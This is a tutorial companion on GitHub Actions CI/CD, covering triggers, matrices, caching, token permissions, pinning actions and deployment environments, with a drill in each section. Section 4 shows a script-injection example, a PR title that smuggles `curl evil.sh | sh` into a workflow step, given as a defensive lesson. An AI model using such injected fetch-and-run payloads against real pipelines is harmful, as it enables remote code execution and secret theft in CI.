# 006 · Deep dive: CI/CD with GitHub Actions

> Optional companion to [the lesson](README.md). Read one section per sitting (~10 min each).
> Every section ends with a **Drill**: a small change to `exercise/ci.yml`. `./check.sh` must still print `PASS` (it also runs `actionlint` if installed). Nothing here needs a GitHub account; pushing to a scratch repo is optional.

Some drills use a helper that prints one field of your workflow with the track's own YAML loader. Define it once in your shell, from the lesson folder:

```bash
q() { python3 -c 'import sys; sys.path.insert(0, "../../lib"); from checklib import load_yaml, get; print(get(load_yaml("exercise/ci.yml"), sys.argv[1]))' "$@"; }
q jobs.test.strategy.matrix
```

Contents:
1. [Triggers and events](#1-triggers-and-events)
2. [Jobs, needs and matrices](#2-jobs-needs-and-matrices)
3. [Caching and speed](#3-caching-and-speed)
4. [Permissions, secrets and untrusted input](#4-permissions-secrets-and-untrusted-input)
5. [Supply chain: pinning actions](#5-supply-chain-pinning-actions)
6. [Deployments: environments, concurrency and immutable artifacts](#6-deployments-environments-concurrency-and-immutable-artifacts)

---

## 1. Triggers and events

### The events you'll use most
| Event | Fires on | Notes |
|---|---|---|
| `push` | commits pushed to a branch or tag | filter with `branches`, `tags`, `paths` |
| `pull_request` | PR opened, updated (`synchronize`), reopened | runs on a merge commit of the PR into the base; fork PRs get no secrets |
| `workflow_dispatch` | the "Run workflow" button or `gh workflow run` | can take typed `inputs` |
| `schedule` | cron, in UTC | runs on the default branch only; can be delayed at busy times |
| `pull_request_target` | like `pull_request`, but in the base repo's context with secrets | dangerous; see section 4 |
| `workflow_call` | another workflow calling this one | reusable workflows |

### What `github.ref` contains
| Event | `github.ref` |
|---|---|
| push to main | `refs/heads/main` |
| push of tag v1.2.0 | `refs/tags/v1.2.0` |
| pull_request #42 | `refs/pull/42/merge` |

That's why the deploy gate checks both `github.event_name == 'push'` and `github.ref == 'refs/heads/main'`: a PR never has a `refs/heads/...` ref, and the double check says exactly what you mean.

### Filters
```yaml
on:
  push:
    branches: [main]
    tags: ["v*"]
    paths-ignore: ["**.md", "docs/**"]
  pull_request:
    paths-ignore: ["**.md", "docs/**"]
```

Gotcha: if a workflow is skipped by a path filter, its checks never report. If those checks are **required** by branch protection, a docs-only PR waits forever on a "pending" check. Common fixes: don't make path-filtered workflows required, or keep the workflow running and skip *steps* or *jobs* inside it.

`branches` on `pull_request` filters by the PR's **base** branch, not the branch the PR comes from.

### Scheduled workflows
`schedule` uses POSIX cron syntax (`"0 3 * * 1"` = Mondays 03:00 UTC). The shortest interval is every 5 minutes. In public repositories, scheduled workflows are disabled automatically after 60 days without repository activity.

**Drill:** add `paths-ignore: ["**.md"]` to both `push` and `pull_request`, and add `workflow_dispatch:` so you can run the pipeline by hand. Check: `q on.pull_request` prints `{'paths-ignore': ['**.md']}`, and `./check.sh` passes. In a sentence in a comment, note what you'd do about required checks.

---

## 2. Jobs, needs and matrices

### Jobs run in parallel by default
Each job gets a fresh runner (a new VM on GitHub-hosted runners). Nothing on disk carries over between jobs; pass data with **job outputs** (small strings) or **artifacts** (files). `needs` turns jobs into a graph.

```yaml
jobs:
  build:
    outputs:
      image: ${{ steps.meta.outputs.image }}
    steps:
      - id: meta
        run: echo "image=app:${{ github.sha }}" >> "$GITHUB_OUTPUT"
  deploy:
    needs: build
    steps:
      - run: echo "deploying $IMAGE"
        env:
          IMAGE: ${{ needs.build.outputs.image }}
```

### When dependent jobs are skipped
If a job in `needs` fails or is skipped, the dependent job is skipped too, unless its `if:` says otherwise:

| `if:` | Runs when |
|---|---|
| (none) / `success()` | all `needs` succeeded |
| `failure()` | one of them failed (good for notifications) |
| `always()` | regardless, even if the run was cancelled |
| `!cancelled()` | regardless of failures, but not on cancel |

Any custom `if:` without a status function implicitly includes `success()`. That's why the solution's `deploy` condition still waits for `build` to pass.

### Matrices
```yaml
    strategy:
      fail-fast: false
      max-parallel: 4
      matrix:
        os: [ubuntu-24.04, macos-15]
        python-version: ["3.11", "3.12"]
        exclude:
          - os: macos-15
            python-version: "3.11"
        include:
          - os: ubuntu-24.04
            python-version: "3.13"
            experimental: true
    runs-on: ${{ matrix.os }}
    continue-on-error: ${{ matrix.experimental == true }}
```

- The matrix is the cross product (here 2 × 2 = 4), minus `exclude`, plus `include` entries that don't match an existing combination. Maximum 256 jobs per workflow run.
- `fail-fast` defaults to **true**: the first failure cancels the other matrix jobs. That saves minutes but hides whether the failure is version-specific. The solution turns it off.
- Quote versions: `3.10` unquoted is the YAML number `3.1`.

### Runner choice costs money
On private repositories, minutes on macOS runners are billed at a higher rate than Linux (and Windows sits in between). A full OS matrix on every push adds up. A common split: Linux on every PR, the full matrix nightly or before a release. Public repositories get standard GitHub-hosted runners for free.

**Drill:** add `os: [ubuntu-24.04, macos-15]` to the test matrix with `runs-on: ${{ matrix.os }}`, and `exclude` macOS with Python 3.11. Check: `q jobs.test.strategy.matrix` shows the three keys, `./check.sh` passes, and you can explain why this matrix produces 3 jobs, not 4.

---

## 3. Caching and speed

### How `actions/cache` works
A cache entry is a tarball stored under a **key**. On a step's start it tries an exact key match, then each `restore-keys` prefix, most recent first. At the end of the job, if there was no exact hit, it saves under the key.

```yaml
      - uses: actions/cache@v4
        with:
          path: ~/.cache/pip
          key: pip-${{ runner.os }}-${{ hashFiles('requirements.txt') }}
          restore-keys: |
            pip-${{ runner.os }}-
```

- Put everything that should invalidate the cache into the key: OS, tool version, a hash of the lockfile.
- `restore-keys` give a *partial* hit (an older cache) when requirements change: most packages are still there.
- Caches are immutable: an exact hit is never re-saved, even if the job added files.

### `setup-python`'s built-in cache
`cache: pip` does the above for you, keyed on a hash of your dependency files (by default it looks for `requirements.txt` files in the repository). Use `cache-dependency-path` to name the files explicitly, for example `requirements-dev.txt` or `pyproject.toml`. It caches pip's download cache, not the installed environment, so `pip install` still runs, just without downloading.

### Scope and limits
- A run can restore caches created on its own branch and on the default branch (and, for a PR, the base branch). Caches created on a feature branch are not visible to other feature branches. That's a security boundary as well as a convenience.
- Each repository gets a limited cache storage (10 GB by default); old entries are evicted, and entries not accessed for 7 days are removed.

### Docker layer cache
`cache-from: type=gha` / `cache-to: type=gha,mode=max` store BuildKit layers in the same Actions cache. `mode=max` also caches intermediate stages of multi-stage builds; `mode=min` (the default) only the final image's layers. Bigger caches compete for that repository limit.

### Other speed levers
- `concurrency` with `cancel-in-progress: true` stops paying for runs nobody will look at.
- Split slow suites into parallel jobs or matrix shards.
- `timeout-minutes` caps the damage from a hang (the default is 360 minutes).

**Drill:** add `cache-dependency-path: requirements.txt` under `setup-python`'s `with:`, then run `./check.sh`. Then write (as a comment, or in a scratch repo) the equivalent `actions/cache@v4` step with a `hashFiles` key and a `restore-keys` fallback, and explain in one line which of the two you'd keep and why.

---

## 4. Permissions, secrets and untrusted input

### The `GITHUB_TOKEN`
Every run gets a short-lived token for the repository. Its default permissions depend on a repository or organization setting (newer repositories default to read-only; older ones may be read-write). Don't rely on the default: declare it. As soon as you set `permissions:`, every scope you don't list becomes `none`.

```yaml
permissions:
  contents: read          # top level: the floor for every job

jobs:
  release:
    permissions:
      contents: write     # this job only: create a release
      packages: write     # push to GitHub Container Registry
  deploy:
    permissions:
      contents: read
      id-token: write     # request an OIDC token for cloud login (lesson 011)
```

A job-level `permissions:` replaces the top-level one for that job, it doesn't add to it. That's why `deploy` above repeats `contents: read`.

### Secrets
- Read them through `env:` on the step that needs them, not at the workflow level where every step (and every third-party action) can see them.
- GitHub masks registered secret values in logs. Values derived from a secret (base64, a substring, a JSON field) are not masked. Mask computed values yourself with `echo "::add-mask::$VALUE"`.
- Secrets aren't passed to workflows triggered by pull requests from forks. Dependabot PRs get their own, separate Dependabot secrets.

### Script injection
`${{ }}` is substituted into the script **before** the shell runs. If the value comes from a user, it becomes code:

```yaml
# Vulnerable: a PR titled  a"; curl evil.sh | sh; echo "  runs that command
- run: echo "Title is ${{ github.event.pull_request.title }}"

# Safe: the value arrives as data in an environment variable
- run: echo "Title is $TITLE"
  env:
    TITLE: ${{ github.event.pull_request.title }}
```

Treat titles, branch names, issue bodies, commit messages and review comments as untrusted.

### `pull_request_target` and `workflow_run`
Both run in the context of the base repository, with secrets and a write-capable token, even when triggered by a fork. That's safe only if the workflow never checks out or runs code from the PR. "Check out the PR head and run its tests" under `pull_request_target` hands your secrets to any fork author. Keep untrusted builds on `pull_request`.

### A YAML gotcha in `run:`
`run: echo "PR title: $TITLE"` is invalid YAML: an unquoted value can't contain `: `. Quote the whole value, rephrase, or use a block scalar (`run: |`). `check.sh` catches this when PyYAML is installed; `actionlint` always does.

**Drill:** add a step to the `test` job that prints the PR title safely: `if: github.event_name == 'pull_request'`, with the title passed through `env: TITLE: ...` and `run: echo "PR title is $TITLE"`. Then give the `deploy` job its own `permissions:` block with `contents: read` and `id-token: write`. Check: `./check.sh` passes, `q jobs.deploy.permissions` shows both, and `grep -n 'run:.*github.event' exercise/ci.yml` finds nothing.

---

## 5. Supply chain: pinning actions

### What `uses:` really pulls
`uses: owner/repo@ref` downloads that repository at `ref` and runs it with the job's token and whatever secrets the step can see. The ref can be:

| Ref | Stable? | Notes |
|---|---|---|
| branch (`@main`) | no | changes with every push upstream |
| major tag (`@v4`) | mostly | maintainers move it to each new v4.x release; a compromised account can move it anywhere |
| exact tag (`@v4.2.2`) | mostly | tags can still be force-moved |
| full commit SHA | yes | the only immutable reference |

This isn't theoretical. In March 2025 the popular `tj-actions/changed-files` action was compromised and its version tags were repointed to a malicious commit that dumped CI secrets into build logs (CVE-2025-30066). Workflows pinned to a full SHA of an earlier commit were not affected.

### Pinning in practice
```yaml
      - uses: actions/checkout@<40-hex-commit-sha> # v4.2.2
```

Keep the version in a comment for humans. To find the SHA without trusting a web page, ask git:

```bash
git ls-remote --tags https://github.com/actions/checkout 'v4.2.2*'
```

If the output has a line ending in `^{}`, that's the commit an annotated tag points to; use that SHA.

### Keeping pins fresh
Pinned SHAs don't get security fixes on their own. Let a bot propose updates. With Dependabot, a `.github/dependabot.yml` in the repo:

```yaml
version: 2
updates:
  - package-ecosystem: "github-actions"
    directory: "/"
    schedule:
      interval: "weekly"
```

Dependabot understands SHA pins with a version comment and updates both. Renovate does too.

### Other controls
- Organization or repository settings can restrict which actions may run (e.g. only GitHub-authored, verified creators, or an allow-list).
- Prefer actions from organizations you'd trust with your secrets; read the source of small ones, or replace them with a few lines of shell.
- Actions referenced with `docker://image:tag` have the same problem; pin images by digest.

**Drill:** pin `actions/checkout` in all jobs to a full commit SHA with a `# vX.Y.Z` comment, using `git ls-remote` as above to look it up (this reads public data and needs no account). Check: `./check.sh` passes (its pin rule accepts 40 hex characters), and `grep -c 'actions/checkout@[0-9a-f]\{40\}' exercise/ci.yml` counts every checkout step.

---

## 6. Deployments: environments, concurrency and immutable artifacts

### Environments
`environment: production` attaches the job to a named environment configured in the repository settings. It can have:
- **required reviewers**: the job waits until someone approves it (availability depends on your plan and whether the repository is public);
- a **wait timer**;
- **deployment branch and tag rules**: only `main` (or `v*` tags) may deploy to it, enforced by GitHub even if someone edits the workflow's `if:`;
- **environment secrets**: available only to jobs running in that environment, after approval.

Put production credentials in environment secrets, not repository secrets, so a workflow on another branch can't read them. The map form adds a link shown on the run and in the PR:

```yaml
    environment:
      name: production
      url: https://example.com
```

### Concurrency semantics
In one concurrency group, at most **one** job runs and **one** waits. When a new job joins a group that already has a pending one, the older pending job is **cancelled**, whatever `cancel-in-progress` says. `cancel-in-progress: false` only protects the *running* job.

For deploys that's usually what you want: if three merges land during a deploy, the next deploy should ship the newest commit, not each one in turn. It does mean an intermediate commit may never be deployed on its own.

### Build once, deploy that
Tag the image with `${{ github.sha }}`, push it once, and deploy that exact tag (better, its digest). Never rebuild in the deploy job: a rebuild can pull a newer base image or dependency and ship something nobody tested. The job-output pattern from section 2 passes the tag along. The solution sets `push: false` because there is no registry here; a real pipeline would log in and push in `build`.

### Rollbacks are deploys too
A rollback is "deploy a previous known-good SHA". Make that path cheap: keep old images in the registry, make the deploy script take a tag, and use `workflow_dispatch` with an input for manual redeploys.

### Long-lived cloud keys
Storing a cloud access key in `DEPLOY_TOKEN` works, but the key lives forever. With OpenID Connect (`id-token: write`), the job requests a short-lived token that the cloud provider exchanges for temporary credentials, scoped to this repository and environment. Lesson 011 covers it.

**Drill:** make `build` expose `outputs.image` from a step `id: meta` that writes `image=app:${{ github.sha }}` to `$GITHUB_OUTPUT`, use that output as the build's `tags:`, and pass `${{ needs.build.outputs.image }}` to the deploy script through `env:` instead of the raw SHA. Switch `environment:` to the map form with a `url`. Check: `q jobs.build.outputs` shows `image`, `./check.sh` passes, and if `actionlint` is installed it confirms the `needs.build.outputs.image` reference is valid.

---

## Further reading
- [Workflow syntax for GitHub Actions](https://docs.github.com/en/actions/writing-workflows/workflow-syntax-for-github-actions)
- [Events that trigger workflows](https://docs.github.com/en/actions/writing-workflows/choosing-when-your-workflow-runs/events-that-trigger-workflows)
- [Security hardening for GitHub Actions](https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions)
- [Controlling permissions for GITHUB_TOKEN](https://docs.github.com/en/actions/writing-workflows/choosing-what-your-workflow-does/controlling-permissions-for-github_token)
- [Caching dependencies to speed up workflows](https://docs.github.com/en/actions/writing-workflows/choosing-what-your-workflow-does/caching-dependencies-to-speed-up-workflows)
- [Managing environments for deployment](https://docs.github.com/en/actions/managing-workflow-runs-and-deployments/managing-deployments/managing-environments-for-deployment)
- [Keeping your actions up to date with Dependabot](https://docs.github.com/en/code-security/dependabot/working-with-dependabot/keeping-your-actions-up-to-date-with-dependabot)
- [actionlint](https://github.com/rhysd/actionlint)

Back to [the lesson](README.md).
